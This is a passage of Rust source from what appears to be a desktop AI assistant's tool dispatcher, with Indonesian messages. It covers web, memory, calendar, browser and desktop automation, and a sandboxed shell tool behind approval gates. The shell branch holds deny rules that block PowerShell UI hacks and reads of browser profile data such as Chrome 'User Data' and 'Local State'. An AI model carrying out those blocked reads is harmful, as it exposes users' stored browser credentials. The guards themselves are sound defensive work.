                .unwrap_or(10)
                .clamp(1, 25) as usize;
            if list.is_empty() {
                return Ok("Tidak ada notifikasi.".to_string());
            }
            let lines: Vec<String> = list
                .iter()
                .take(limit)
                .map(|n| {
                    let st = if n.read { "read" } else { "unread" };
                    let app = if n.app.is_empty() { "?" } else { &n.app };
                    format!("[{}] [{}] {} — {}", app, st, n.title, n.body)
                })
                .collect();
            Ok(lines.join("\n"))
        }
        "rate_usd_idr" => Ok(ask::rate_answer().await),
        "web_search" => {
            let q = g_str("query");
            let limit = args.get("limit").and_then(|v| v.as_u64()).unwrap_or(5) as usize;
            crate::backend::web::web_search(&q, limit).await
        }
        "web_fetch" => {
            let url = g_str("url");
            let max_chars = args
                .get("max_chars")
                .and_then(|v| v.as_u64())
                .unwrap_or(2500) as usize;
            crate::backend::web::web_fetch(&url, max_chars).await
        }
        "weather" => {
            let loc = g_str("location");
            crate::backend::web::weather(&loc).await
        }
        "currency_rate" => {
            let from = g_str("from");
            let to = g_str("to");
            let amount = args.get("amount").and_then(|v| v.as_f64()).unwrap_or(1.0);
            crate::backend::web::currency_rate(&from, &to, amount).await
        }
        "memory_save" => {
            let fact = g_str("fact");
            if fact.is_empty() {
                return Err("fakta memori kosong".to_string());
            }
            let cat = g_str("category");
            match crate::logic::memory::save(&svc.store, Some(&svc.ui), &fact, &cat) {
                Some(e) => Ok(format!("Tersimpan ke memori [{}]: {}", e.id, e.fact)),
                None => Err("gagal menyimpan memori".to_string()),
            }
        }
        "memory_delete" => {
            let id = g_str("id");
            let query = g_str("query");
            let needle = if !id.is_empty() { id } else { query };
            let n = crate::logic::memory::delete(&svc.store, Some(&svc.ui), &needle);
            if n > 0 {
                Ok(format!("Menghapus {} entri memori.", n))
            } else {
                Err("tidak ada memori yang cocok".to_string())
            }
        }
        "memory_list" => {
            let list = crate::logic::memory::load(&svc.store);
            if list.is_empty() {
                Ok("Memori jangka panjang kosong.".to_string())
            } else {
                let lines: Vec<String> = list
                    .iter()
                    .map(|m| format!("[{}] ({}) {}", m.id, m.category, m.fact))
                    .collect();
                Ok(lines.join("\n"))
            }
        }
        "browser_snapshot" => {
            let q = args
                .get("query")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let browser = args
                .get("browser")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let include_text = args
                .get("include_text")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            ui_auto::browser_snapshot(q, browser, include_text).await
        }
        "browser_act" => {
            let action = g_str("action");
            let browser = args
                .get("browser")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let target = args
                .get("target")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let text = args
                .get("text")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let key = args
                .get("key")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let actions = args
                .get("actions")
                .and_then(|v| v.as_array())
                .cloned();
            let amount = args
                .get("amount")
                .and_then(|v| v.as_i64())
                .map(|n| n as i32);
            let clear = args
                .get("clear")
                .and_then(|v| v.as_bool());
            let snapshot_after = args
                .get("snapshot_after")
                .and_then(|v| v.as_bool());
            if action.eq_ignore_ascii_case("scroll") {
                let raw_dir = target.as_deref().unwrap_or("down").to_ascii_lowercase();
                let dir = match raw_dir.as_str() {
                    "top" | "up" => "up",
                    "left" => "left",
                    "right" => "right",
                    _ => "down",
                };
                svc.guide_overlay.ensure_window_started(svc.ui.clone());
                svc.voice.hotkeys.set_escape_captured(true);
                svc.guide_overlay.set_pointer_scrolling_here(dir, amount.unwrap_or(5));
            } else if action.eq_ignore_ascii_case("batch") {
                if let Some(last_scroll) = actions.as_ref().and_then(|arr| {
                    arr.iter().rev().find(|a| {
                        a.get("action")
                            .and_then(|v| v.as_str())
                            .is_some_and(|s| s.eq_ignore_ascii_case("scroll"))
                    })
                }) {
                    let raw_dir = last_scroll
                        .get("target")
                        .and_then(|v| v.as_str())
                        .unwrap_or("down")
                        .to_ascii_lowercase();
                    let dir = match raw_dir.as_str() {
                        "top" | "up" => "up",
                        "left" => "left",
                        "right" => "right",
                        _ => "down",
                    };
                    let amt = last_scroll
                        .get("amount")
                        .and_then(|v| v.as_i64())
                        .unwrap_or(5) as i32;
                    svc.guide_overlay.ensure_window_started(svc.ui.clone());
                    svc.voice.hotkeys.set_escape_captured(true);
                    svc.guide_overlay.set_pointer_scrolling_here(dir, amt);
                }
            }
            ui_auto::browser_act(
                action,
                browser,
                target,
                text,
                key,
                actions,
                amount,
                clear,
                snapshot_after,
            )
            .await
        }
        "desktop_snapshot" => {
            let app = args
                .get("app")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let q = args
                .get("query")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            ui_auto::desktop_snapshot(app, q).await
        }
        "desktop_act" => {
            let action = g_str("action");
            let app = args
                .get("app")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let target = args
                .get("target")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let text = args
                .get("text")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let key = args
                .get("key")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            ui_auto::desktop_act(action, app, target, text, key).await
        }
        "selabar_integration" => {
            let action = g_str("action");
            match action.as_str() {
                "status" => {
                    let s = svc.store.get_settings();
                    let hooks = crate::backend::agent_hooks::inspect_agent_hooks_status();
                    let ob = crate::backend::integrations::probe_openbot(&svc.store).await;
                    let mcp_connected =
                        crate::backend::integrations::read_openbot_mcp_connected(s.bridge_server_port);
                    let events: Vec<CalendarEvent> =
                        serde_json::from_value(svc.store.get("calendarEvents")).unwrap_or_default();
                    let gcal_count = events.iter().filter(|e| !e.gcal_id.trim().is_empty()).count();
                    let has_cid = !s.gcal_client_id.trim().is_empty();
                    let gem_ok = !svc.store.read_gemini_api_key(None).is_empty();
                    let oai_ok = !svc.store.read_openai_api_key(None).is_empty();
                    let rtr_ok = !s.dn_router_base_url.trim().is_empty();
                    let bots_list = if ob.agents.is_empty() {
                        "belum ada".to_string()
                    } else {
                        ob.agents
                            .iter()
                            .map(|(_, n)| n.as_str())
                            .collect::<Vec<_>>()
                            .join(", ")
                    };
                    Ok(format!(
                        "Status Integrasi SelaBar:\n\
                        - Google Calendar (Gmail): {} (akun: {}, Client ID terisi: {}, event tersinkron: {})\n\
                        - OpenBot: diaktifkan={}, online={}, bot terdeteksi: {} (MCP port {}: {})\n\
                        - Agent Hooks: {}\n\
                        - API Key AI: Gemini={}, OpenAI/Groq={}, LocalRouter={}",
                        if s.gcal_enabled { "Terhubung" } else { "Belum terhubung" },
                        if s.gcal_account_email.trim().is_empty() { "-" } else { s.gcal_account_email.trim() },
                        if has_cid { "ya" } else { "belum" },
                        gcal_count,
                        if s.openbot_enabled { "ya" } else { "tidak" },
                        if ob.ok { "ya" } else { "tidak" },
                        bots_list,
                        s.bridge_server_port,
                        if mcp_connected { "terdeteksi aktif" } else { "belum terpasang di OpenBot" },
                        hooks.summary_line(),
                        if gem_ok { "ya" } else { "belum" },
                        if oai_ok { "ya" } else { "belum" },
                        if rtr_ok { "ya" } else { "belum" },
                    ))
                }
                "open_settings" => {
                    let target = g_str("target");
                    let target_eff = if target.is_empty() {
                        "integrations".to_string()
                    } else {
                        target
                    };
                    let open_guide = args
                        .get("open_guide")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false);
                    svc.ui.send(UiEvent::OpenIntegrationSettings {
                        target: target_eff.clone(),
                        open_guide,
                    });
                    Ok(format!(
                        "Panel pengaturan '{}' sudah dibuka langsung di layar pengguna.",
                        target_eff
                    ))
                }
                "gcal_open_console" => {
                    system::open_url_async("https://console.cloud.google.com/apis/credentials");
                    svc.ui.send(UiEvent::OpenIntegrationSettings {
                        target: "gcal".to_string(),
                        open_guide: true,
                    });
                    Ok("Google Cloud Console sudah dibuka di browser bersama panel Google Calendar + Panduan Setup di SelaBar Settings.".to_string())
                }
                "gcal_generate_link" => {
                    let s = svc.store.get_settings();
                    let cid = s.gcal_client_id.trim().to_string();
                    let csec = svc.store.read_gcal_client_secret(None);
                    if cid.is_empty() {
                        svc.ui.send(UiEvent::OpenIntegrationSettings {
                            target: "gcal".to_string(),
                            open_guide: true,
                        });
                        return Ok("Client ID Google belum diisi, jadi link login belum bisa dibuat. Saya sudah membuka panel Google Calendar + Panduan Setup di SelaBar Settings. Pandu pengguna membuat Desktop OAuth Client ID (aktifkan Google Calendar API, pilih Audience External + tambah email ke Test users, buat Desktop app Client ID) lalu tempel Client ID & Secret ke kotak yang terbuka.".to_string());
                    }
                    svc.ui.send(UiEvent::OpenIntegrationSettings {
                        target: "gcal".to_string(),
                        open_guide: false,
                    });
                    let st_c = svc.store.clone();
                    let ui_c = svc.ui.clone();
                    let cancel_flag = Arc::new(AtomicBool::new(false));
                    svc.rt.spawn(async move {
                        crate::backend::gcal::start_oauth_flow(
                            st_c,
                            ui_c,
                            cid,
                            csec,
                            false,
                            cancel_flag,
                        )
                        .await;
                    });
                    tokio::time::sleep(std::time::Duration::from_millis(160)).await;
                    Ok("Link login Google Calendar sudah dibuat dan disalin ke clipboard pengguna! Arahkan pengguna untuk paste (Ctrl+V) di browser tempat akun Google mereka login, pilih akun, lalu klik Allow — SelaBar akan otomatis tersambung.".to_string())
                }
                "gcal_sync" => {
                    match crate::backend::gcal::sync_events(&svc.store, &svc.ui).await {
                        Ok(cnt) => Ok(format!("Google Calendar berhasil disinkronkan ({} event).", cnt)),
                        Err(e) => Err(e),
                    }
                }
                "openbot_enable" => {
                    let mut m = serde_json::Map::new();
                    m.insert("openbotEnabled".to_string(), Value::Bool(true));
                    m.insert("bridgeServerEnabled".to_string(), Value::Bool(true));
                    svc.store.patch_settings(Some(&svc.ui), m);
                    svc.ui.send(UiEvent::OpenIntegrationSettings {
                        target: "openbot".to_string(),
                        open_guide: false,
                    });
                    let ob = crate::backend::integrations::probe_openbot(&svc.store).await;
                    let s = svc.store.get_settings();
                    let mcp_ok =
                        crate::backend::integrations::read_openbot_mcp_connected(s.bridge_server_port);
                    Ok(format!(
                        "OpenBot & MCP Bridge diaktifkan dan panel OpenBot dibuka. {} Status MCP di OpenBot: {}.",
                        ob.message,
                        if mcp_ok { "sudah terpasang ✓" } else { "salin URL & Header MCP dari panel OpenBot yang terbuka lalu tempel di OpenBot -> MCP Servers -> HTTP" }
                    ))
                }
                _ => Err("action selabar_integration tidak dikenali".to_string()),
            }
        }
        "draw_guide" => {
            let target_raw = g_str("target");
            let label = g_str("label");
            let detail = g_str("detail");
            let kind = {
                let k = g_str("kind").to_ascii_lowercase();
                if matches!(
                    k.as_str(),
                    "rect" | "circle" | "pulse" | "arrow" | "underline" | "freehand" | "scribble" | "text"
                ) {
                    k
                } else {
                    "rect".to_string()
                }
            };
            let color = g_str("color");
            let append = args.get("append").and_then(|v| v.as_bool()).unwrap_or(false);
            let points: Vec<(i32, i32)> = args
                .get("points")
                .and_then(|v| v.as_array())
                .map(|arr| {
                    arr.iter()
                        .filter_map(|p| {
                            if let Some(pair) = p.as_array() {
                                Some((pair.first()?.as_i64()? as i32, pair.get(1)?.as_i64()? as i32))
                            } else if let Some(obj) = p.as_object() {
                                Some((obj.get("x")?.as_i64()? as i32, obj.get("y")?.as_i64()? as i32))
                            } else {
                                None
                            }
                        })
                        .collect()
                })
                .unwrap_or_default();
            let persistent = args
                .get("persistent")
                .and_then(|v| v.as_bool())
                .unwrap_or(append || matches!(kind.as_str(), "freehand" | "scribble" | "underline" | "text"));
            let step_index = args.get("step_index").and_then(|v| v.as_u64()).unwrap_or(1) as u32;
            let total_steps = args.get("total_steps").and_then(|v| v.as_u64()).unwrap_or(1) as u32;
            let auto_advance_on_click = args
                .get("auto_advance_on_click")
                .and_then(|v| v.as_bool())
                .unwrap_or(!persistent);

            let table = tokio::task::spawn_blocking(|| ui_auto::capture_element_table(None, 80))
                .await
                .unwrap_or_default();
            svc.screen_ring.update_uia_hash(table.hash);

            let rect = if let Some(id_num) = parse_hash_elem_id(&target_raw) {
                if let Some(el) = table.find_by_id(id_num) {
                    el.rect
                } else {
                    return Err(format!("Elemen #{} tidak ditemukan pada jendela aktif.", id_num));
                }
            } else if !target_raw.is_empty() {
                let visual_hit = if crate::logic::grounding::is_visual_region_query(&target_raw) {
                    resolve_visual_bbox_with_svc(svc, &target_raw, Some(&table)).await
                } else {
                    None
                };
                if let Some(hit) = visual_hit {
                    hit.rect
                } else if let Some(hit) = resolve_target_with_svc(svc, &target_raw, &table).await {
                    hit.rect
                } else if let (Some(x), Some(y)) = (
                    args.get("x").and_then(|v| v.as_i64()),
                    args.get("y").and_then(|v| v.as_i64()),
                ) {
                    let w = args.get("w").and_then(|v| v.as_i64()).unwrap_or(80).max(16) as i32;
                    let h = args.get("h").and_then(|v| v.as_i64()).unwrap_or(40).max(16) as i32;
                    (x as i32, y as i32, w, h)
                } else {
                    return Err(format!("Target panduan '{}' tidak ditemukan.", target_raw));
                }
            } else if let (Some(nx), Some(ny)) = (
                args.get("norm_x").and_then(|v| v.as_i64().or_else(|| v.as_f64().map(|f| f.round() as i64))),
                args.get("norm_y").and_then(|v| v.as_i64().or_else(|| v.as_f64().map(|f| f.round() as i64))),
            ) {
                let srect = physical_screen_rect_for_svc(svc);
                let Some((px, py)) = map_norm1000_to_screen_px(nx, ny, srect) else {
                    return Err("koordinat norm_x/norm_y tidak valid.".to_string());
                };
                let w = args.get("w").and_then(|v| v.as_i64()).unwrap_or(96).max(20) as i32;
                let h = args.get("h").and_then(|v| v.as_i64()).unwrap_or(44).max(20) as i32;
                (px - w / 2, py - h / 2, w, h)
            } else if let (Some(x), Some(y)) = (
                args.get("x").and_then(|v| v.as_i64()),
                args.get("y").and_then(|v| v.as_i64()),
            ) {
                let w = args.get("w").and_then(|v| v.as_i64()).unwrap_or(80).max(16) as i32;
                let h = args.get("h").and_then(|v| v.as_i64()).unwrap_or(40).max(16) as i32;
                (x as i32, y as i32, w, h)
            } else if !points.is_empty() {
                (0, 0, 0, 0)
            } else {
                return Err("draw_guide membutuhkan target, points, norm_x/norm_y, atau koordinat x, y.".to_string());
            };

            let ann = crate::events::GuideAnnotation {
                id: format!("guide-{}", now_unix_ms()),
                label: if label.is_empty() {
                    if target_raw.is_empty() {
                        "Lihat area ini".to_string()
                    } else {
                        target_raw.clone()
                    }
                } else {
                    label
                },
                detail,
                step_index,
                total_steps,
                rect,
                kind,
                auto_advance_on_click,
                points,
                color,
                persistent,
            };
            svc.guide_overlay.ensure_window_started(svc.ui.clone());
            svc.voice.hotkeys.set_escape_captured(true);
            if append {
                svc.guide_overlay.append_steps(vec![ann.clone()]);
            } else {
                push_guide_annotations(svc, vec![ann.clone()]);
            }
            Ok(format!(
                "Coretan/panduan ditampilkan ({}): {}.",
                ann.kind, ann.label
            ))
        }
        "clear_guide" => {
            svc.guide_overlay.clear();
            svc.ui.send(UiEvent::GuideOverlayClear);
            Ok("Semua coretan dan sorotan panduan dihapus.".to_string())
        }
        "screen_inspect" | "inspect_ui_table" => {
            let max_items = args
                .get("max_items")
                .and_then(|v| v.as_u64())
                .unwrap_or(80)
                .clamp(10, 200) as usize;
            let (table, wins) = tokio::task::spawn_blocking(move || {
                (
                    ui_auto::capture_element_table(None, max_items),
                    system::list_visible_windows_info(),
                )
            })
            .await
            .unwrap_or_default();
            svc.screen_ring.update_uia_hash(table.hash);
            if svc.store.get_settings().ai_screen_stream_enabled {
                let _ = svc.screen_ring.capture_now_if_stale(500);
            }
            let win_line = wins
                .iter()
                .take(12)
                .map(|(_, stem, title)| format!("[{}] {}", stem, title.chars().take(40).collect::<String>()))
                .collect::<Vec<_>>()
                .join(" | ");
            Ok(format!(
                "Jendela terbuka: {}\n\n{}",
                if win_line.is_empty() { "(kosong)".to_string() } else { win_line },
                table.format_for_llm(5800)
            ))
        }
        "desktop_action" | "background_act" => {
            execute_unified_desktop_action(svc, args).await
        }
        "dexter_point" => {
            let target = g_str("target");
            if target.is_empty() {
                return Err("parameter 'target' kosong.".to_string());
            }
            let do_act = args.get("act").and_then(|v| v.as_bool()).unwrap_or(false);
            let table = tokio::task::spawn_blocking(|| ui_auto::capture_element_table(None, 80))
                .await
                .unwrap_or_default();
            svc.screen_ring.update_uia_hash(table.hash);
            if svc.store.get_settings().ai_screen_stream_enabled {
                let _ = svc.screen_ring.capture_now_if_stale(500);
            }
            let Some(hit) = resolve_target_with_svc(svc, &target, &table).await else {
                svc.guide_overlay.hide_pointer();
                return Err(format!("Target '{}' tidak ditemukan oleh grounding/Dexter.", target));
            };
            if do_act {
                let s = svc.store.get_settings();
                let cmd = if let Some(eid) = hit.elem_id {
                    crate::logic::line_dsl::DslCommand::ClickElem(eid)
                } else {
                    crate::logic::line_dsl::DslCommand::ClickXY(hit.x, hit.y)
                };
                let act_msg = dispatch_dsl_command(
                    svc,
                    &cmd,
                    &table,
                    &s.dn_ai_access_mode,
                    "adaptive",
                    "Dexter Grounding",
                )
                .await?;
                Ok(format!(
                    "Ditemukan di ({}, {}) [tier={}, source={}]. {}",
                    hit.x, hit.y, hit.tier, hit.source, act_msg
                ))
            } else {
                svc.guide_overlay.ensure_window_started(svc.ui.clone());
                svc.guide_overlay.set_pointer_acting(hit.x, hit.y, format!("Target: {}", target));
                Ok(format!(
                    "Ditemukan di ({}, {}) rect={:?} [tier={}, source={}, conf={:.2}].",
                    hit.x, hit.y, hit.rect, hit.tier, hit.source, hit.confidence
                ))
            }
        }
        "shell" => {
            let cmd = g_str("cmd");
            if is_powershell_ui_hack(&cmd) {
                return Err(
                    "DITOLAK: Jangan gunakan PowerShell Add-Type / using System / user32 untuk membuka aplikasi, fokus jendela, klik, scroll, atau menggambar di layar. Gunakan tool native SelaBar: open_app, list_windows, focus_window, screen_inspect, desktop_action, dexter_point, atau draw_guide."
                        .to_string(),
                );
            }
            if is_browser_install_probe(&cmd) {
                return Err(
                    "DITOLAK: Jangan membaca atau mengintip folder instalasi maupun data profil browser ($env:LOCALAPPDATA\\Google\\Chrome\\User Data, Local State, Program Files\\Phi Browser, Chrome, Edge, Firefox, Zen, resources, app.asar) lewat shell. Profil dan UI browser sudah terlihat di screenshot — langsung pakai desktop_action, open_app, focus_window, list_windows, atau open_tab."
                        .to_string(),
                );
            }
            let ws_dir = {
                let d = svc.store.get_settings().ai_workspace_dir;
                let t = d.trim().to_string();
                if t.is_empty() { None } else { Some(t) }
            };
            let res = system::run_sandboxed_shell_in_dir(&cmd, ws_dir, cancel).await;
            if res.get("ok").and_then(|v| v.as_bool()) == Some(true) {
                let out = res.get("out").and_then(|v| v.as_str()).unwrap_or("").trim();
                if out.is_empty() {
                    Ok("Perintah selesai.".to_string())
                } else {
                    Ok(out.chars().take(1600).collect())
                }
            } else {
                let out = res
                    .get("out")
                    .and_then(|v| v.as_str())
                    .unwrap_or("perintah shell gagal");
                Err(out.to_string())
            }
        }
        _ => Err(format!("tool '{}' tidak dikenali", tool)),
    }
}

#[derive(Debug, Clone)]
pub struct ExecutionOutput {
    pub text: String,
    pub cmd: String,
    pub cmd_ok: Option<bool>,
    pub ok: bool,
}

fn intent_cmd_label(intent: &Intent) -> String {
    match intent {
        Intent::DiagnoseSystem => "diagnose_system".to_string(),
        Intent::YoutubePlay { query, .. } => format!("youtube_play \"{}\"", query),
        Intent::Youtube { query } => format!("youtube \"{}\"", query),
        Intent::OpenTab { site, .. } => format!("open_tab {}", site),
        Intent::OpenApp { app, .. } => format!("open_app {}", app),
        Intent::SearchFile { query, .. } => format!("search_file \"{}\"", query),
        Intent::Whatsapp { contact, .. } => format!("whatsapp -> {}", contact),
        Intent::Volume { level: Some(l), .. } => format!("volume {}%", l),
        Intent::Volume { delta: Some(d), .. } => format!("volume {:+}%", d),
        Intent::Media { action } => format!("media {}", action),
        Intent::Theme { mode, .. } => format!("theme {}", mode),
        Intent::TodoAdd { text } => format!("todo_add \"{}\"", text),
        Intent::ReminderAdd { text, .. } => format!("reminder_add \"{}\"", text),
        _ => String::new(),
    }
}

pub async fn run_deterministic_intent(
    svc: &BackendServices,
    intent: Intent,
    silent: bool,
) -> Result<String, String> {
    run_deterministic_intent_ext(svc, intent, silent, None).await
}

async fn run_deterministic_intent_ext(
    svc: &BackendServices,
    intent: Intent,
    silent: bool,
    ask_run_id: Option<u64>,
) -> Result<String, String> {
    match intent {
        Intent::DiagnoseSystem => {
            let msg = execute_tool(svc, "diagnose_system", &Map::new(), false).await?;
            let spoken = msg.lines().take(3).collect::<Vec<_>>().join(". ");
            say_if_enabled(svc, silent, &spoken);
            Ok(msg)
        }
        Intent::Theme { mode, .. } => {
            let mut m = Map::new();
            m.insert("mode".to_string(), Value::String(mode));
            let msg = execute_tool(svc, "theme", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::Time => {
            let now = Local::now();
            let msg = format!("Sekarang jam {}.{:02}", now.hour(), now.minute());
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::TodoList => {
            let list: Vec<TodoItem> =
                serde_json::from_value(svc.store.get("todos")).unwrap_or_default();
            let undone: Vec<&str> = list
                .iter()
                .filter(|t| !t.done && !t.label.trim().is_empty())
                .take(5)
                .map(|t| t.label.as_str())
                .collect();
            let msg = if undone.is_empty() {
                "Daftar tugasmu kosong.".to_string()
            } else {
                format!("Tugas kamu: {}", undone.join(", "))
            };
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::TodoAdd { text } => {
            let mut m = Map::new();
            m.insert("text".to_string(), Value::String(text));
            let msg = execute_tool(svc, "todo_add", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::Timer { ms } => {
            let due = now_unix_ms() + ms as i64;
            let mut m = Map::new();
            m.insert("text".to_string(), Value::String("Timer".to_string()));
            m.insert("at".to_string(), Value::from(due));
            let _ = execute_tool(svc, "reminder_add", &m, false).await?;
            let mins = (ms / 60_000).max(1);
            let msg = format!("Timer {} menit dimulai.", mins);
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::ReminderAdd { text, at } => {
            let due = match at {
                TimeRef::Relative { ms } => now_unix_ms() + ms as i64,
                TimeRef::Absolute { ts_ms, .. } => ts_ms,
            };
            let mut m = Map::new();
            m.insert("text".to_string(), Value::String(text));
            m.insert("at".to_string(), Value::from(due));
            let msg = execute_tool(svc, "reminder_add", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::Volume { level, delta } => {
            let mut m = Map::new();
            if let Some(l) = level {
                m.insert("level".to_string(), Value::from(l));
            }
            if let Some(d) = delta {
                m.insert("delta".to_string(), Value::from(d));
            }
            let msg = execute_tool(svc, "volume", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::Media { action } => {
            let mut m = Map::new();
            m.insert("action".to_string(), Value::String(action));
            let msg = execute_tool(svc, "media", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::YoutubePlay { query, newest } => {
            let mut m = Map::new();
            m.insert("query".to_string(), Value::String(query));
            m.insert("newest".to_string(), Value::Bool(newest));
            let msg = execute_tool(svc, "youtube_play", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::Youtube { query } => {
            let mut m = Map::new();
            m.insert("query".to_string(), Value::String(query));
            let msg = execute_tool(svc, "youtube", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::Whatsapp { contact, message } => {
            let mut m = Map::new();
            m.insert("contact".to_string(), Value::String(contact.clone()));
            m.insert("message".to_string(), Value::String(message.clone()));
            let needs_gate = if let Some(rid) = ask_run_id {
                let ok = request_ask_inline_approval(
                    svc,
                    rid,
                    "whatsapp",
                    &format!("Kirim WhatsApp ke {}?", contact),
                    &message,
                )
                .await;
                if !ok {
                    return Err("Pengiriman WhatsApp dibatalkan.".to_string());
                }
                false
            } else {
                true
            };
            let msg = execute_tool(svc, "whatsapp", &m, needs_gate).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::OpenTab { site, url, .. } => {
            let mut m = Map::new();
            m.insert("site".to_string(), Value::String(site));
            if let Some(u) = url {
                m.insert("url".to_string(), Value::String(u));
            }
            let msg = execute_tool(svc, "open_tab", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::SearchFile { query, hint } => {
            let mut m = Map::new();
            m.insert("query".to_string(), Value::String(query));
            if let Some(h) = hint {
                m.insert("hint".to_string(), Value::String(h));
            }
            let msg = execute_tool(svc, "search_file", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::OpenApp { app, .. } => {
            let mut m = Map::new();
            m.insert("app".to_string(), Value::String(app));
            let msg = execute_tool(svc, "open_app", &m, false).await?;
            say_if_enabled(svc, silent, &msg);
            Ok(msg)
        }
        Intent::Unknown { raw } => Err(format!("tidak dikenali: {}", raw)),
    }
}

fn prefer_local_parser(_surface: RouterSurface) -> bool {
    false
}

fn is_router_unavailable_err(err: &str) -> bool {
    let low = err.to_lowercase();
    low.contains("api key")
        || low.contains("9router")
        || low.contains("http 401")
        || low.contains("http 404")
        || low.contains("http 5")
}

pub async fn run_plan(
    svc: &BackendServices,
    plan: ActionPlan,
    silent: bool,
    surface: RouterSurface,
) -> String {
    run_plan_internal(svc, plan, silent, surface, None, "").await.text
}

async fn run_plan_internal(
    svc: &BackendServices,
    plan: ActionPlan,
    silent: bool,
    surface: RouterSurface,
    ask_run_id: Option<u64>,
    user_text: &str,
) -> ExecutionOutput {
    if plan.steps.is_empty() {
        let out = clean_markdown(&plan.say);
        if !out.is_empty() {
            say_if_enabled(svc, silent, &out);
        }
        return ExecutionOutput {
            text: out,
            cmd: String::new(),
            cmd_ok: None,
            ok: true,
        };
    }

    let steps: Vec<PlanStep> = plan.steps.into_iter().take(MAX_STEPS).collect();
    let mut ui_steps: Vec<VoiceStepStatus> = steps
        .iter()
        .map(|s| VoiceStepStatus {
            label: friendly_step_label(s),
            state: StepProgress::Pending,
        })
        .collect();

    let cmd_summary = steps
        .iter()
        .map(friendly_step_label)
        .collect::<Vec<_>>()
        .join(" && ");

    let access_mode = svc.store.get_settings().dn_ai_access_mode;
    let risky: Vec<(String, String)> = steps
        .iter()
        .filter_map(|s| step_needs_approval(s, &access_mode))
        .collect();
    if !risky.is_empty() {
        let title = risky[0].0.clone();
        let detail = if risky.len() == 1 {
            risky[0].1.clone()
        } else {
            risky
                .iter()
                .enumerate()
                .map(|(i, (_, d))| format!("{}. {}", i + 1, d))
                .collect::<Vec<_>>()
                .join("\n")
        };

        if surface == RouterSurface::Voice {
            set_voice_ui(svc, "Menunggu Izin...", &title, Some(ui_steps.clone()));
        }

        let approved = if let Some(rid) = ask_run_id {
            request_ask_inline_approval(svc, rid, &steps[0].tool, &title, &detail).await
        } else {
            request_user_approval(svc, &steps[0].tool, &title, &detail).await
        };

        if !approved {
            let cancel_msg = "Aksi dibatalkan.".to_string();
            say_if_enabled(svc, silent, &cancel_msg);
            if surface == RouterSurface::Voice {
                set_voice_ui(svc, "Selesai", &cancel_msg, Some(ui_steps));
            }
            if let Some(rid) = ask_run_id {
                svc.ui.send(UiEvent::AskHarnessStep {
                    run_id: rid,
                    step_label: steps[0].tool.clone(),
                    cmd_display: Some(cmd_summary.clone()),
                    done: true,
                    ok: false,
                });
            }
            return ExecutionOutput {
                text: cancel_msg,
                cmd: cmd_summary,
                cmd_ok: Some(false),
                ok: false,
            };
        }
    }

    if let Some(rid) = ask_run_id {
        svc.ui.send(UiEvent::AskHarnessStep {
            run_id: rid,
            step_label: steps[0].tool.clone(),
            cmd_display: Some(cmd_summary.clone()),
            done: false,
            ok: true,
        });
    }

    let mut last_msg = clean_markdown(&plan.say);
    let mut substantive_outputs: Vec<(&str, String)> = Vec::new();
    for (idx, step) in steps.iter().enumerate() {
        ui_steps[idx].state = StepProgress::Active;
        if surface == RouterSurface::Voice {
            set_voice_ui(
                svc,
                &format!("{}/{}: {}", idx + 1, steps.len(), ui_steps[idx].label),
                &last_msg,
                Some(ui_steps.clone()),
            );
        }

        match execute_tool(svc, &step.tool, &step.args, false).await {
            Ok(msg) => {
                ui_steps[idx].state = StepProgress::Done;
                if matches!(
                    step.tool.as_str(),
                    "diagnose_system"
                        | "shell"
                        | "search_file"
                        | "read_file"
                        | "calendar_add"
                        | "youtube_play"
                        | "web_search"
                        | "web_fetch"
                        | "weather"
                        | "currency_rate"
                        | "rate_usd_idr"
                ) {
                    substantive_outputs.push((step.tool.as_str(), msg.clone()));
                }
                last_msg = msg;
            }
            Err(err) => {
                ui_steps[idx].state = StepProgress::Failed;
                let fail_msg = format!("Gagal di langkah {} ({}): {}", idx + 1, step.tool, err);
                say_if_enabled(svc, silent, &fail_msg);
                if surface == RouterSurface::Voice {
                    set_voice_ui(svc, "Gagal", &fail_msg, Some(ui_steps));
                }
                if let Some(rid) = ask_run_id {
                    svc.ui.send(UiEvent::AskHarnessStep {
                        run_id: rid,
                        step_label: step.tool.clone(),
                        cmd_display: Some(cmd_summary.clone()),
                        done: true,
                        ok: false,
                    });
                }
                return ExecutionOutput {
                    text: fail_msg,
                    cmd: cmd_summary,
                    cmd_ok: Some(false),
                    ok: false,
                };
            }
        }

        if idx + 1 < steps.len() {
            tokio::time::sleep(Duration::from_millis(STEP_DELAY_MS)).await;
        }
    }

    if let Some(rid) = ask_run_id {
        svc.ui.send(UiEvent::AskHarnessStep {
            run_id: rid,
            step_label: "Selesai".to_string(),
            cmd_display: Some(cmd_summary.clone()),
            done: true,
            ok: true,
        });
    }

    let has_shell_out = substantive_outputs
        .iter()
